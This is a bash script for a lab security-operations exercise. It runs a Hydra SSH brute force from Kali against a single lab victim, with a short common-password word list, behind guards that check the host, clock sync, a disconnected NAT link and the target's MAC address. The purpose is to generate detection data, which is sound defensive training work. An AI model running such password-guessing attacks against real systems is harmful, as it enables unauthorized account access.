#!/usr/bin/env bash
# Mini SOC, scenario 1: SSH brute force from Kali against aegis-victim (lab only).
#
# Runs on Kali as the normal kali user (no sudo needed). Tries 6 usernames x 8 common
# passwords = 48 guesses against 192.168.56.30:22 and nothing else. None of the
# passwords is expected to work: this is a failed brute force (option A).
#
# Before attacking, four guards must pass, or nothing is sent:
#   1. this machine is Kali
#   2. Kali's clock is synced to the lab time server (needed for time-to-detect)
#   3. Kali's NAT adapter (eth0) has no link, so no traffic can leave the lab
#   4. 192.168.56.30 answers with aegis-victim's MAC address (ARP)
# All times are printed in UTC with milliseconds.

set -uo pipefail

TARGET="192.168.56.30"
TARGET_MAC="08:00:27:63:54:bf"
utc() { date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }

# Guard 1: only on Kali.
[ "$(hostname)" = "kali" ] || { echo "STOP: this is $(hostname), not kali"; exit 1; }

# Guard 2: clock synced.
[ "$(timedatectl show -p NTPSynchronized --value)" = "yes" ] \
  || { echo "STOP: Kali's clock isn't synced yet. Wait a minute and run again."; exit 1; }

# Guard 3: NAT link down (a missing or unreadable carrier file counts as down).
carrier="$(cat /sys/class/net/eth0/carrier 2>/dev/null || echo 0)"
[ "$carrier" = "0" ] || { echo "STOP: eth0 (NAT) still has a link. Unplug it first."; exit 1; }

# Guard 4: the target is aegis-victim at layer 2.
ping -c 1 -W 1 "$TARGET" >/dev/null 2>&1 || true
ip neigh show "$TARGET" | grep -qi "lladdr $TARGET_MAC" \
  || { echo "STOP: $TARGET doesn't answer with $TARGET_MAC"; ip neigh show "$TARGET"; exit 1; }

echo "Guards passed: kali, clock synced, NAT link down, $TARGET is $TARGET_MAC"

# Word lists in a private temp folder, removed on exit.
work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT
printf '%s\n' root admin ubuntu test oracle labadmin > "$work/users.txt"
printf '%s\n' 123456 password admin ubuntu qwerty letmein changeme 'P@ssw0rd' > "$work/passwords.txt"

echo "ATTACK START (UTC): $(utc)"
# -I: ignore an old restore file; -t 4: four parallel connections (Hydra's advice for SSH)
hydra -I -t 4 -L "$work/users.txt" -P "$work/passwords.txt" "ssh://$TARGET"
rc=$?
echo "ATTACK END   (UTC): $(utc)   hydra exit code: $rc"
